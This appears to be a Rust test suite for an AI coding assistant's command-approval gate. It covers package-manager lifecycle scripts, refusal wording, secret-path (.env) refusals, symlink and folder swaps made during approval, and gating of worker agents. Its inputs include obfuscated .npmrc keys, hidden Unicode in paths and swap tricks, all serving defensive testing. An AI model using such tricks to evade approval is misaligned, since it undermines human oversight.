// --- npm, pnpm and yarn: no script the program runs is hidden ---

const MANAGERS: [&str; 3] = ["npm", "pnpm", "yarn"];
const NOT_JSON: &str =
    "package.json cannot be parsed as JSON in UTF-8, so its scripts cannot be shown: nothing ran";
const NOTE: char = crate::core::ai::chat::approval::NOTE_MARK;

fn note(text: &str) -> String {
    format!("{NOTE}{text}")
}

fn install_note() -> String {
    note("workspace: any scripts of its root and other packages run too and are not shown")
}

// npm and pnpm drop a byte order mark and run what follows.
#[tokio::test]
async fn a_byte_order_mark_hides_no_script() {
    let w = world();
    std::fs::write(
        w.proj.join("package.json"),
        "\u{feff}{\"scripts\": {\"postinstall\": \"a\"}}",
    )
    .unwrap();
    for program in MANAGERS {
        assert!(
            script_of(&w, program, &["install"])
                .await
                .unwrap()
                .contains("postinstall: a"),
            "{program}"
        );
    }
}

#[tokio::test]
async fn a_manager_refuses_a_package_json_it_cannot_show() {
    let w = world();
    let manifest = w.proj.join("package.json");
    let refuses = async |why: &str, case: &str| {
        for program in MANAGERS {
            for args in [&["install"][..], &["test"]] {
                assert_eq!(
                    refused(&w, command(program, args, None)).await,
                    (why.into(), false),
                    "{case} {program} {args:?}"
                );
            }
        }
    };
    std::fs::write(&manifest, b"{\"d\": \"\xff\", \"scripts\": {}}").unwrap();
    refuses(NOT_JSON, "utf8").await;
    std::fs::write(&manifest, "// c\n{}").unwrap();
    refuses(NOT_JSON, "comment").await;
    std::fs::write(
        &manifest,
        format!(r#"{{"d": "{}"}}"#, "x".repeat(256 * 1024)),
    )
    .unwrap();
    refuses(TOO_BIG, "big").await;
    std::fs::remove_file(&manifest).unwrap();
    std::fs::write(w.proj.join("real.json"), "{}").unwrap();
    std::os::unix::fs::symlink("real.json", &manifest).unwrap();
    refuses(NOT_PLAIN, "link").await;
}

#[tokio::test]
async fn each_manager_shows_every_script_its_install_runs() {
    let w = world();
    let names = [
        "preinstall",
        "install",
        "postinstall",
        "prepublish",
        "preprepare",
        "prepare",
        "postprepare",
        "predependencies",
        "dependencies",
        "postdependencies",
        "pnpm:devPreinstall",
    ];
    let scripts: serde_json::Map<String, Value> = names
        .iter()
        .map(|name| ((*name).to_owned(), Value::from("x")))
        .collect();
    package(&w, &Value::Object(scripts).to_string());
    let lines = |names: &[&str]| {
        names
            .iter()
            .map(|name| format!("{name}: x"))
            .collect::<Vec<_>>()
            .join("\n")
    };
    let npm = lines(&names[..10]);
    for verb in ["install", "ci"] {
        assert_eq!(script_of(&w, "npm", &[verb]).await, Some(npm.clone()));
    }
    let pnpm = [
        "pnpm:devPreinstall",
        "preinstall",
        "install",
        "postinstall",
        "preprepare",
        "prepare",
        "postprepare",
    ];
    assert_eq!(
        script_of(&w, "pnpm", &["install"]).await,
        Some(lines(&pnpm))
    );
    let yarn = [
        "preinstall",
        "install",
        "postinstall",
        "prepublish",
        "prepare",
    ];
    assert_eq!(
        script_of(&w, "yarn", &["install"]).await,
        Some(lines(&yarn))
    );
}

// pnpm installs before `run` and `test` when dependencies are out of date.
#[tokio::test]
async fn pnpm_run_and_test_show_the_install_that_may_come_first() {
    let w = world();
    package(&w, r#"{"postinstall": "a", "x": "b", "test": "c"}"#);
    let first = note("pnpm installs first if dependencies are out of date, running:");
    assert_eq!(
        script_of(&w, "pnpm", &["run", "x"]).await,
        Some(format!("{first}\npostinstall: a\nx: b"))
    );
    assert_eq!(
        script_of(&w, "pnpm", &["test"]).await,
        Some(format!("{first}\npostinstall: a\ntest: c"))
    );
    assert_eq!(
        script_of(&w, "npm", &["run", "x"]).await.as_deref(),
        Some("x: b")
    );
}

#[tokio::test]
async fn each_manager_shows_the_build_of_a_binding_gyp() {
    let w = world();
    std::fs::write(w.proj.join("binding.gyp"), "{}").unwrap();
    let gyp = "install: node-gyp rebuild (binding.gyp)";
    let shown = async |program: &str| script_of(&w, program, &["install"]).await;
    package(&w, r#"{"install": ""}"#);
    for program in MANAGERS {
        assert_eq!(shown(program).await.as_deref(), Some(gyp), "{program}");
    }
    // yarn builds whatever `preinstall` says; npm obeys `gypfile: false`.
    package(&w, r#"{"preinstall": "a"}"#);
    assert_eq!(shown("npm").await.as_deref(), Some("preinstall: a"));
    assert_eq!(shown("pnpm").await.as_deref(), Some("preinstall: a"));
    assert_eq!(shown("yarn").await, Some(format!("preinstall: a\n{gyp}")));
    std::fs::write(w.proj.join("package.json"), r#"{"gypfile": false}"#).unwrap();
    assert_eq!(shown("npm").await, None);
    assert_eq!(shown("pnpm").await.as_deref(), Some(gyp));
}

#[tokio::test]
async fn yarn_run_needs_a_script_with_a_command() {
    let w = world();
    for value in [r#""""#, "1", "null"] {
        package(&w, &format!(r#"{{"x": {value}}}"#));
        assert_eq!(
            refused(&w, command("yarn", &["run", "x"], None)).await,
            ("subcommand not allowed".into(), false),
            "{value}"
        );
    }
}

#[tokio::test]
async fn an_install_in_a_workspace_says_more_runs_than_it_shows() {
    let w = world();
    std::fs::create_dir(w.proj.join("m")).unwrap();
    std::fs::write(w.proj.join("m/package.json"), "{}").unwrap();
    let ask = async |program: &str, args: &[&str], cwd: Option<&str>| {
        let asks = Asks::new(Decision::Denied("the user declined"));
        let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
        d.call(command(program, args, cwd)).await;
        let [ApprovalAsk::Exec { script, .. }] = &asks.asked()[..] else {
            panic!("{:?}", asks.asked());
        };
        script.clone()
    };
    // npm and yarn read `workspaces`, from the folder or a parent.
    let root = w.proj.join("package.json");
    for manifest in [r#"{"workspaces": ["m"]}"#, "{,}"] {
        std::fs::write(&root, manifest).unwrap();
        for program in ["npm", "yarn"] {
            assert_eq!(
                ask(program, &["install"], Some("m")).await,
                Some(install_note()),
                "{manifest} {program}"
            );
        }
    }
    std::fs::write(&root, r#"{"workspaces": ["m"]}"#).unwrap();
    assert_eq!(ask("npm", &["ci"], None).await, Some(install_note()));
    assert_eq!(
        ask("npm", &["install", "--ignore-scripts"], None).await,
        None
    );
    assert_eq!(ask("pnpm", &["install"], None).await, None);
    // Only a command that selects workspaces runs their scripts otherwise.
    package(&w, r#"{"x": "a"}"#);
    assert_eq!(
        ask("npm", &["run", "x"], None).await.as_deref(),
        Some("x: a")
    );
    std::fs::write(&root, r#"{"workspaces": ["m"], "scripts": {"x": "a"}}"#).unwrap();
    let selected = format!(
        "{}\nx: a",
        note("workspace: this runs the script of the packages it selects, which is not shown")
    );
    assert_eq!(
        ask("npm", &["run", "x"], None).await.as_deref(),
        Some("x: a")
    );
    for flag in ["--workspaces", "--workspace=m", "-ws", "--work=m"] {
        assert_eq!(
            ask("npm", &["run", "x", flag], None).await,
            Some(selected.clone()),
            "{flag}"
        );
    }
    // npm drops a byte order mark and unquotes a key.
    for npmrc in [
        "workspaces=true\n",
        "\u{feff}workspaces=true\n",
        "\"workspaces\"=true\n",
        "'workspace'=m\n",
        "Include-Workspace-Root=true\n",
        "\"work\\u0073paces\"=true\n",
        "work${X?}spaces=true\n",
    ] {
        std::fs::write(w.proj.join(".npmrc"), npmrc).unwrap();
        assert_eq!(
            ask("npm", &["run", "x"], None).await,
            Some(selected.clone()),
            "{npmrc:?}"
        );
    }
    // pnpm reads its own file.
    std::fs::write(w.proj.join("pnpm-workspace.yaml"), "packages:\n  - m\n").unwrap();
    assert_eq!(
        ask("pnpm", &["install"], Some("m")).await,
        Some(install_note())
    );
    let first = note(
        "workspace: pnpm may install first, running scripts of the other packages, which are not shown",
    );
    assert_eq!(
        ask("pnpm", &["run", "x"], None).await,
        Some(format!("{first}\nx: a"))
    );
}

// What decides what a manager runs is checked again after the wait.
#[tokio::test]
async fn what_a_manager_would_run_may_not_change_while_it_waits() {
    type Change = fn(&Path);
    let cases: [(&str, Change); 4] = [
        ("npm", |manifest| {
            std::fs::write(manifest, "{\"name\":\"a\"} // c").unwrap()
        }),
        ("npm", |manifest| {
            std::fs::write(manifest.with_file_name("binding.gyp"), "{}").unwrap()
        }),
        ("yarn", |manifest| {
            std::fs::write(manifest, r#"{"name":"a","workspaces":["m"]}"#).unwrap()
        }),
        ("pnpm", |manifest| {
            std::fs::write(manifest.with_file_name("pnpm-workspace.yaml"), "").unwrap()
        }),
    ];
    for (program, change) in cases {
        assert_eq!(
            install_after_a_wait(program, change).await,
            PACKAGE_CHANGED,
            "{program}"
        );
    }
}

// --- review fixes: the line about an earlier cancelled run ---

#[test]
fn the_line_about_an_earlier_run_is_capped_however_long_the_paths_are() {
    use crate::runtime::tools::integrity::Kind;
    use unicode_width::UnicodeWidthStr;
    let long = format!(".git/{}", "d/".repeat(300));
    let many: Vec<_> = (0..40).map(|_| change(Kind::Added, &long)).collect();
    let line = exec::earlier_note(&many).expect("told");
    assert!(line.width() <= 240, "{} columns", line.width());
    assert!(
        line.starts_with("40 places under .git were touched by a cancelled run"),
        "{line}"
    );
    assert!(line.ends_with('\u{2026}'), "{line}");
    let one = exec::earlier_note(&[change(Kind::Changed, ".git/config")]).unwrap();
    assert!(
        one.starts_with("1 place under .git was touched by a cancelled run"),
        "{one}"
    );
    assert!(one.contains("changed .git/config"), "{one}");
    assert!(!one.contains('\u{2026}'), "{one}");
}

// The names in the line are the program's and the line is on a `y` prompt.
#[test]
fn the_earlier_line_writes_out_what_cannot_be_seen_in_a_path() {
    use crate::runtime::tools::integrity::Kind;
    let odd = change(Kind::Added, "a\n\u{202e}b/.git/config");
    let line = exec::earlier_note(&[odd]).unwrap();
    assert!(
        line.contains("a\u{27e8}newline\u{27e9}\u{27e8}U+202E\u{27e9}b/.git/config"),
        "{line}"
    );
}

// --- review fixes: a run that fails once it has started ---

// The helper cannot be started: `run_jailed` returns an error. The model still
// gets what an earlier cancelled run changed, in an error result.
#[tokio::test]
async fn a_run_that_cannot_start_is_an_error_that_still_reports_the_sink() {
    use crate::runtime::tools::integrity::Kind;
    let mut w = runnable(HELPER, gate());
    let missing = w.base().join("no-such-helper");
    Arc::get_mut(&mut w.host).unwrap().exec.helper = Some(missing);
    w.host
        .exec
        .sink(key())
        .push(vec![change(Kind::Added, ".git/hooks/pre-commit")]);
    let (out, _) = w.run(after_dashes("go")).await;
    assert!(
        out.is_error && out.text.starts_with("could not run"),
        "{out:?}"
    );
    assert!(
        out.text.contains("added .git/hooks/pre-commit"),
        "{}",
        out.text
    );
    assert!(w.host.exec.sink(key()).drain().is_empty());
}

/// A WSL drive `<tmp>/mnt/c` beside HOME, with a project at
/// `Users/ana/Documents/app`, set as the host's drives.
pub(super) fn drive_project(w: &World) -> PathBuf {
    let drive = w.home.parent().unwrap().join("mnt/c");
    let app = drive.join("Users/ana/Documents/app");
    std::fs::create_dir_all(&app).unwrap();
    std::fs::write(app.join("Cargo.toml"), "[package]\n").unwrap();
    w.host.set_drives(WinDrives::new(
        vec![drive.clone()],
        Some(drive.join("Users/ana")),
    ));
    app
}

/// The refusal of every command and git verb in the drive folder `app`
/// before the user grants it (openspec `wsl-drive-access` D10).
pub(super) fn ungranted_text(app: &Path) -> String {
    let shown = app.display();
    format!(
        "path not available: the chat's folder {shown} is on a Windows drive, where writes, commands and git need your permission; ask the user to run /cd {shown}"
    )
}

// openspec `wsl-drive-access` task 3.3: before the grant a command in a drive
// folder gets the folder-level text and asks nothing; a grant for another
// folder does not count.
#[tokio::test]
async fn a_command_in_an_ungranted_drive_folder_gets_the_folder_text() {
    let w = world();
    let app = drive_project(&w);
    let other = app.parent().unwrap().join("other");
    std::fs::create_dir_all(&other).unwrap();
    let asks = Asks::new(Decision::Sent);
    for grant in [None, Some(other)] {
        let (d, _rx) = w.turn_granted(&app, asks.clone(), exec_set(), grant.clone());
        let out = d.call(command("cargo", &["test"], None)).await;
        assert!(out.is_error, "{grant:?}");
        assert_eq!(out.text, ungranted_text(&app), "{grant:?}");
    }
    assert!(asks.asked().is_empty());
    assert!(!w.host.exec.gate.is_busy(key()));
}

// Task 3.3: with the grant the command runs, with the folder as its cwd.
#[tokio::test]
async fn a_command_in_a_granted_drive_folder_runs_there() {
    let w = runnable(HELPER, gate());
    let app = drive_project(&w);
    std::fs::create_dir_all(app.join("sub")).unwrap();
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn_granted(&app, asks.clone(), exec_set(), Some(app.clone()));
    for (cwd, ran_in) in [(None, app.clone()), (Some("sub"), app.join("sub"))] {
        let out = d.call(command("cargo", &["test", "--", "x"], cwd)).await;
        assert!(!out.is_error, "{out:?}");
        assert!(out.text.starts_with("exit code 0 after "), "{}", out.text);
        assert!(
            out.text.contains(&format!("{}\n", ran_in.display())),
            "{}",
            out.text
        );
    }
    assert_eq!(asks.asked().len(), 2);
}

// Task 3.3: a broad drive folder (a drive root, `Users`, a profile root) is
// broad like HOME even with a grant for it, and HOME stays broad whatever the
// grant.
#[tokio::test]
async fn a_broad_drive_folder_stays_broad_with_a_grant() {
    let w = world();
    let app = drive_project(&w);
    let profile = app.parent().unwrap().parent().unwrap().to_path_buf();
    let users = profile.parent().unwrap().to_path_buf();
    let drive = users.parent().unwrap().to_path_buf();
    let asks = Asks::new(Decision::Sent);
    for broad in [drive, users, profile] {
        let (d, _rx) = w.turn_granted(&broad, asks.clone(), exec_set(), Some(broad.clone()));
        let out = d.call(command("cargo", &["test"], None)).await;
        assert_eq!(
            out.text,
            format!(
                "path not available: the chat's folder is {}, where commands cannot run; ask the user to run /cd <project folder>",
                broad.display()
            ),
            "{broad:?}"
        );
    }
    let (d, _rx) = w.turn_granted(&w.home, asks.clone(), exec_set(), Some(w.home.clone()));
    let out = d.call(command("cargo", &["test"], None)).await;
    assert_eq!(
        out.text,
        "path not available: the chat's folder is your home, a folder above it or /, where commands cannot run; ask the user to run /cd <project folder>"
    );
    assert!(asks.asked().is_empty());
}

// --- W6: a worker's commands ---

/// A run manager of three workers that records what the host tells it ran.
#[derive(Default)]
struct Recorder {
    ran: Mutex<Vec<(crate::core::ai::orchestra::WorkerId, Ran)>>,
}

use crate::core::ai::orchestra::commands::{Ran, RanEnd};

impl crate::runtime::tools::Orchestra for Recorder {
    fn call(&self, _: crate::core::ai::orchestra::tools::OrchCall) -> BoxFuture<'static, Outcome> {
        async {
            Outcome {
                text: String::new(),
                is_error: false,
            }
        }
        .boxed()
    }

    fn allows(
        &self,
        _: crate::core::ai::orchestra::RunId,
        _: crate::core::ai::orchestra::WorkerId,
        _: &crate::core::ai::tools::paths::SecretRoots,
        _: &Path,
        _: &str,
    ) -> Option<PathBuf> {
        None
    }

    fn workers(&self, _: crate::core::ai::orchestra::RunId) -> usize {
        3
    }

    fn allows_write(
        &self,
        _: crate::core::ai::orchestra::RunId,
        _: crate::core::ai::orchestra::WorkerId,
        _: &Path,
    ) -> bool {
        true
    }

    fn ran(
        &self,
        _: crate::core::ai::orchestra::RunId,
        worker: crate::core::ai::orchestra::WorkerId,
        ran: Ran,
    ) {
        self.ran.lock().unwrap().push((worker, ran));
    }
}

impl World {
    /// The turn of worker 2 of 3 of run 1 in pane 1, a `code` worker on
    /// `ollama>llama3:8b` with Exec, its batch keyed by its own session.
    fn worker_turn(
        &self,
        approver: Arc<dyn Approver>,
        handle: Arc<Recorder>,
    ) -> (Arc<dyn Dispatch>, mpsc::Receiver<StreamEvent>) {
        use crate::core::ai::{
            chat::approval::worker_label,
            config::Task,
            orchestra::{RunId, WorkerId},
        };
        let (tx, rx) = mpsc::channel(32);
        let mut scope = TurnScope::new(tx, Locality::Local, self.proj.clone());
        scope.approver = approver;
        scope.families = exec_set();
        scope.stage_key = Some(worker_key());
        // Its batch was applied: a worker's command needs it (W6).
        super::files::lock(&self.host.stages).applied_for_test(worker_key());
        scope.read_scope = Some(crate::runtime::tools::WorkerScope {
            handle,
            run: RunId(1),
            worker: WorkerId(2),
            label: worker_label(Task::Code, "ollama", "llama3:8b"),
        });
        (self.host.dispatch(scope), rx)
    }
}

fn worker_key() -> StageKey {
    use crate::core::ai::orchestra::WorkerKey;
    StageKey::Worker(PaneId::for_test(1), WorkerKey::for_test(1, 2))
}

/// The notices among `events`.
fn notices(events: &[StreamEvent]) -> Vec<String> {
    events
        .iter()
        .filter_map(|event| match event {
            StreamEvent::Notice(line) => Some(line.clone()),
            _ => None,
        })
        .collect()
}

// Task 16.3 (command-runner, "Refused while the batch is staged [W6]"): a
// worker whose own batch is staged gets `propose them first`, no prompt
// opens, and a notice naming the worker shows the refusal in the pane.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_worker_with_a_staged_batch_is_refused_and_the_pane_is_told() {
    let w = world();
    let asks = Asks::new(Decision::Sent);
    let recorder = Arc::new(Recorder::default());
    let (d, mut rx) = w.worker_turn(asks.clone(), recorder.clone());
    let staged = d
        .call(Call::WriteFile {
            path: "a.txt".into(),
            content: "x".into(),
        })
        .await;
    assert!(!staged.is_error, "{staged:?}");
    super::tests::events(&mut rx);
    let out = d.call(command("cargo", &["test"], None)).await;
    assert!(out.text.contains("propose them first"), "{out:?}");
    assert!(asks.asked().is_empty(), "no prompt opened");
    let told = notices(&super::tests::events(&mut rx));
    assert_eq!(told.len(), 1, "{told:?}");
    assert!(
        told[0].contains("worker 2/3 code ollama>llama3:8b"),
        "{told:?}"
    );
    assert!(told[0].contains("propose them first"), "{told:?}");
    assert!(recorder.ran.lock().unwrap().is_empty(), "nothing ran");
}

// Task 16.3 (D8, "Busy gate is disclosed [W6]"): a sibling's running command
// refuses the worker with `CHAT_BUSY` before any prompt, and the pane is told.
#[tokio::test]
async fn a_worker_is_refused_while_a_sibling_runs_and_the_pane_is_told() {
    let w = world();
    let held = w.host.exec.gate.acquire(key()).await.unwrap();
    let asks = Asks::new(Decision::Sent);
    let (d, mut rx) = w.worker_turn(asks.clone(), Arc::default());
    let out = d.call(command("cargo", &["test"], None)).await;
    assert_eq!(out.text, "a command is already running in this chat");
    assert!(asks.asked().is_empty());
    let told = notices(&super::tests::events(&mut rx));
    assert_eq!(told.len(), 1, "{told:?}");
    assert!(told[0].contains("worker 2/3"), "{told:?}");
    assert!(told[0].contains("already running"), "{told:?}");
    drop(held);
}

// GUARD: a chat's refusal adds no notice: its own row says it.
#[tokio::test]
async fn a_chats_refused_command_adds_no_notice() {
    let w = world();
    let held = w.host.exec.gate.acquire(key()).await.unwrap();
    let asks = Asks::new(Decision::Sent);
    let (d, mut rx) = w.turn(&w.proj, asks, exec_set());
    let out = d.call(command("cargo", &["test"], None)).await;
    assert!(out.is_error);
    assert!(notices(&super::tests::events(&mut rx)).is_empty());
    drop(held);
}

// Task 16.5 ("Output reaches the coordinator"): a denied command of a worker
// is recorded as denied, with no output.
#[tokio::test]
async fn a_workers_denied_command_is_recorded_as_denied() {
    let w = world();
    let recorder = Arc::new(Recorder::default());
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.worker_turn(asks, recorder.clone());
    let out = d.call(command("cargo", &["test"], None)).await;
    assert_eq!(out.text, "denied: the user declined");
    let ran = recorder.ran.lock().unwrap().clone();
    assert_eq!(
        ran,
        [(
            crate::core::ai::orchestra::WorkerId(2),
            Ran {
                program: "cargo".into(),
                command: "cargo test".into(),
                end: RanEnd::Denied
            }
        )]
    );
}

// Task 16.5: an approved command of a worker is recorded with lazarobox's
// facts line and the cleaned end of its output; a failing exit is a result.
#[tokio::test]
async fn a_workers_approved_command_is_recorded_with_its_exit_and_tail() {
    let w = runnable(HELPER, gate());
    let recorder = Arc::new(Recorder::default());
    let (d, _rx) = w.worker_turn(Asks::new(Decision::Sent), recorder.clone());
    let out = d.call(after_dashes("fail")).await;
    assert!(out.text.starts_with("exit code 101 after "), "{out:?}");
    let ran = recorder.ran.lock().unwrap().clone();
    let [
        (
            _,
            Ran {
                program,
                command,
                end,
            },
        ),
    ] = &ran[..]
    else {
        panic!("{ran:?}");
    };
    assert_eq!(
        (program.as_str(), command.as_str()),
        ("cargo", "cargo test -- fail")
    );
    let RanEnd::Ended { facts, tail } = end else {
        panic!("{end:?}");
    };
    assert!(facts.starts_with("exit code 101 after "), "{facts}");
    assert!(tail.contains("error: boom"), "{tail}");
    assert!(!tail.contains("untrusted-tool-output"), "{tail}");
}

/// Holds a batch review open for ever and records every other ask, which it
/// declines.
#[cfg(target_os = "linux")]
#[derive(Default)]
struct HoldsTheBatch {
    asked: Mutex<Vec<ApprovalAsk>>,
}

#[cfg(target_os = "linux")]
impl Approver for HoldsTheBatch {
    fn ask(&self, _: CallId, ask: &ApprovalAsk) -> BoxFuture<'static, Answer> {
        if matches!(ask, ApprovalAsk::Batch(_)) {
            return futures::future::pending().boxed();
        }
        self.asked.lock().unwrap().push(ask.clone());
        async { Decision::Denied("the user declined").into() }.boxed()
    }
}

// GUARD (task 16.3, "Refused while the batch is staged" for a batch in
// review): a worker whose proposed batch waits for the user keeps the existing
// in-review refusal (not `propose them first`), no prompt opens, and the pane
// is told.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_worker_with_a_batch_in_review_keeps_its_refusal_and_the_pane_is_told() {
    use crate::core::ai::tools::stage::State;
    let w = world();
    let approver = Arc::new(HoldsTheBatch::default());
    let (d, mut rx) = w.worker_turn(approver.clone(), Arc::default());
    let staged = d
        .call(Call::WriteFile {
            path: "a.txt".into(),
            content: "x".into(),
        })
        .await;
    assert!(!staged.is_error, "{staged:?}");
    let proposer = d.clone();
    let _review = tokio::spawn(async move { proposer.call(Call::ProposeBatch).await });
    let proposed = async {
        loop {
            let state = super::files::lock(&w.host.stages)
                .batch(worker_key())
                .map(|b| b.state());
            if state == Some(State::Proposed) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    };
    tokio::time::timeout(Duration::from_secs(5), proposed)
        .await
        .expect("the batch is proposed");
    super::tests::events(&mut rx);
    let out = d.call(command("cargo", &["test"], None)).await;
    assert_eq!(out.text, "a batch is waiting for the user's review");
    assert!(
        approver.asked.lock().unwrap().is_empty(),
        "no prompt opened"
    );
    let told = notices(&super::tests::events(&mut rx));
    assert_eq!(told.len(), 1, "{told:?}");
    assert!(
        told[0].contains("worker 2/3") && told[0].contains("review"),
        "{told:?}"
    );
}

// Item 2 of the W6a correction: an ask that ends without the user's `y` and
// with a status other than denied (a `Typed` answer, which only a pane run
// takes) did not run the command: it is recorded as denied.
#[tokio::test]
async fn a_workers_command_answered_otherwise_than_yes_is_recorded_as_denied() {
    let w = world();
    let recorder = Arc::new(Recorder::default());
    let (d, _rx) = w.worker_turn(Asks::new(Decision::Typed(2)), recorder.clone());
    d.call(command("cargo", &["test"], None)).await;
    let ran = recorder.ran.lock().unwrap().clone();
    assert_eq!(
        ran.iter().map(|(_, ran)| &ran.end).collect::<Vec<_>>(),
        [&RanEnd::Denied],
        "{ran:?}"
    );
}

// Bug (promo video): a worker staged a folder, then ran a command in it. The
// folder is only staged, so it is not on disk; the disk check came first and
// answered a bare `path not available`, and the same call ran once the batch
// was applied. The staged batch is the reason, and the model must get it.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_worker_running_in_a_staged_folder_is_told_to_propose_first() {
    let w = world();
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.worker_turn(asks.clone(), Arc::default());
    let made = d.call(Call::CreateDir { path: "web".into() }).await;
    assert!(!made.is_error, "{made:?}");
    let out = d.call(command("cargo", &["test"], Some("web"))).await;
    assert!(out.is_error, "{out:?}");
    assert!(out.text.contains("propose them first"), "{out:?}");
    assert!(asks.asked().is_empty(), "no prompt opened");
}

// A folder that is not available says so, and which one: a bare refusal gave
// the next occurrence nothing to diagnose.
#[tokio::test]
async fn a_missing_folder_is_named_in_the_refusal() {
    let w = world();
    let (text, asked) = refused(&w, command("cargo", &["test"], Some("web/app"))).await;
    assert!(!asked);
    assert!(
        text.starts_with("path not available: the folder web/app/ is not a folder"),
        "{text}"
    );
    assert!(text.contains("relative to the chat's folder"), "{text}");
}

// The text must not tell a model what exists. A refused place (a secret
// folder or file, a hidden name) is the bare refusal whether it exists or
// not, and an allowed name gives one text whatever is there: nothing, a
// file, or a link out.
#[tokio::test]
async fn the_refusal_is_no_oracle_for_what_exists() {
    let w = world();
    std::fs::create_dir_all(w.proj.join(".env.d")).unwrap();
    std::fs::write(w.proj.join(".env"), "K=1\n").unwrap();
    std::fs::write(w.proj.join("afile"), "x").unwrap();
    std::os::unix::fs::symlink(&w.home, w.proj.join("out")).unwrap();
    for refused_set in [
        [".env.d", ".env.d/x", ".env.d/y", ".env.d/y/z"],
        [".env", ".env/x", ".env.local", ".env.local/x"],
    ] {
        for cwd in refused_set {
            let (text, _) = refused(&w, command("cargo", &["test"], Some(cwd))).await;
            assert_eq!(text, "path not available", "{cwd}");
        }
    }
    let mut texts = Vec::new();
    for cwd in ["afile", "afile/x", "nofile", "nofile/x", "out", "out/x"] {
        let (text, _) = refused(&w, command("cargo", &["test"], Some(cwd))).await;
        assert!(text.contains("is not a folder"), "{cwd}: {text}");
        texts.push(text.replace(cwd, "<cwd>"));
    }
    texts.dedup();
    assert_eq!(texts.len(), 1, "{texts:?}");
}

// A worker with a staged batch and a typo in `cwd`: the batch is not the
// reason, so the folder is named and nothing says `propose them first`.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_worker_with_a_staged_batch_and_a_typo_cwd_gets_the_folder_named() {
    let w = world();
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.worker_turn(asks, Arc::default());
    let made = d.call(Call::CreateDir { path: "web".into() }).await;
    assert!(!made.is_error, "{made:?}");
    let out = d.call(command("cargo", &["test"], Some("wbe"))).await;
    assert!(
        out.text.contains("the folder wbe/ is not a folder"),
        "{out:?}"
    );
    assert!(!out.text.contains("propose them first"), "{out:?}");
}

// --- the folder that was approved is the folder that runs ---

use std::os::unix::fs::symlink;

const FOLDER_CHANGED: &str = "the folder of the command changed after the question: nothing ran; \
                              call run_command again";

/// Says yes after `change` ran, as if the disk changed while the question was
/// open.
struct Meanwhile {
    change: Box<dyn Fn() + Send + Sync>,
    asked: Mutex<Vec<ApprovalAsk>>,
}

impl Meanwhile {
    fn new(change: impl Fn() + Send + Sync + 'static) -> Arc<Self> {
        Arc::new(Self {
            change: Box::new(change),
            asked: Mutex::default(),
        })
    }
}

impl Approver for Meanwhile {
    fn ask(&self, _: CallId, ask: &ApprovalAsk) -> BoxFuture<'static, Answer> {
        self.asked.lock().unwrap().push(ask.clone());
        (self.change)();
        async { Decision::Sent.into() }.boxed()
    }
}

/// Runs `cargo test` in `cwd` from a chat of `origin`, with `change` done
/// while the question is open: the text of the result.
async fn changed_while_asked(
    w: &World,
    origin: &Path,
    cwd: &str,
    change: impl Fn() + Send + Sync + 'static,
) -> String {
    let asks = Meanwhile::new(change);
    let (d, _rx) = w.turn(origin, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test"], Some(cwd))).await;
    assert_eq!(asks.asked.lock().unwrap().len(), 1, "{out:?}");
    out.text
}

fn retarget(link: &Path, target: &Path) {
    std::fs::remove_file(link).unwrap();
    symlink(target, link).unwrap();
}

#[tokio::test]
async fn a_link_retargeted_while_the_question_is_open_runs_nothing() {
    let w = runnable(HELPER, gate());
    let (a, b, link) = (w.proj.join("a"), w.proj.join("b"), w.proj.join("link"));
    std::fs::create_dir_all(&a).unwrap();
    std::fs::create_dir_all(&b).unwrap();
    symlink(&a, &link).unwrap();
    let text = changed_while_asked(&w, &w.proj, "link", move || retarget(&link, &b)).await;
    assert_eq!(text, FOLDER_CHANGED);
}

#[tokio::test]
async fn a_chat_folder_link_retargeted_while_the_question_is_open_runs_nothing() {
    let w = runnable(HELPER, gate());
    let (other, alias) = (w.home.join("other"), w.home.join("alias"));
    std::fs::create_dir_all(w.proj.join("sub")).unwrap();
    std::fs::create_dir_all(other.join("sub")).unwrap();
    symlink(&w.proj, &alias).unwrap();
    let link = alias.clone();
    let text = changed_while_asked(&w, &alias, "sub", move || retarget(&link, &other)).await;
    assert_eq!(text, FOLDER_CHANGED);
}

#[tokio::test]
async fn a_root_moved_and_replaced_by_a_link_runs_nothing() {
    let w = runnable(HELPER, gate());
    let (proj, moved, other) = (w.proj.clone(), w.home.join("moved"), w.home.join("other"));
    std::fs::create_dir_all(proj.join("sub")).unwrap();
    std::fs::create_dir_all(other.join("sub")).unwrap();
    let text = changed_while_asked(&w, &w.proj, "sub", move || {
        std::fs::rename(&proj, &moved).unwrap();
        symlink(&other, &proj).unwrap();
    })
    .await;
    assert_eq!(text, FOLDER_CHANGED);
}

#[tokio::test]
async fn a_folder_replaced_by_another_of_the_same_name_runs_nothing() {
    let w = runnable(HELPER, gate());
    let (sub, old) = (w.proj.join("sub"), w.proj.join("old"));
    std::fs::create_dir_all(&sub).unwrap();
    let text = changed_while_asked(&w, &w.proj, "sub", move || {
        std::fs::rename(&sub, &old).unwrap();
        std::fs::create_dir(&sub).unwrap();
    })
    .await;
    assert_eq!(text, FOLDER_CHANGED);
}

#[tokio::test]
async fn a_folder_replaced_while_waiting_for_a_slot_runs_nothing() {
    let w = runnable(HELPER, RunGate::new(1, Duration::from_secs(30)));
    let (sub, outside) = (w.proj.join("sub"), w.home.join("outside"));
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::create_dir_all(&outside).unwrap();
    let held = w
        .host
        .exec
        .gate
        .acquire(StageKey::Pane(PaneId::for_test(2)))
        .await
        .unwrap();
    let (d, _rx) = w.turn(&w.proj, Asks::new(Decision::Sent), exec_set());
    let running =
        tokio::spawn(async move { d.call(command("cargo", &["test"], Some("sub"))).await });
    // The chat is claimed once the call waits for the slot.
    while !w.host.exec.gate.is_busy(key()) {
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    std::fs::rename(&sub, w.proj.join("old")).unwrap();
    symlink(&outside, &sub).unwrap();
    drop(held);
    assert_eq!(running.await.unwrap().text, FOLDER_CHANGED);
}

#[tokio::test]
async fn an_untouched_folder_runs_after_one_question() {
    let w = runnable(HELPER, gate());
